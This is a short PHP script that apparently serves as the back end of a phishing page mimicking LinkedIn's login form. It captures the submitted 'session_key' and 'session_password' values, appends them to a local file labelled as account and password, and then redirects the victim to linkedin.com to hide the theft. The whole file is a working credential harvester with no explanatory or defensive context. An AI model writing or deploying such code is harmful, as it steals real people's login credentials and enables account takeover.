<?php

file_put_contents("usernames.txt", "Account: " . $_POST['session_key'] . " Pass: " . $_POST['session_password'] . "\n", FILE_APPEND);
ob_flush();
flush();
header('Location: https://linkedin.com');
exit();
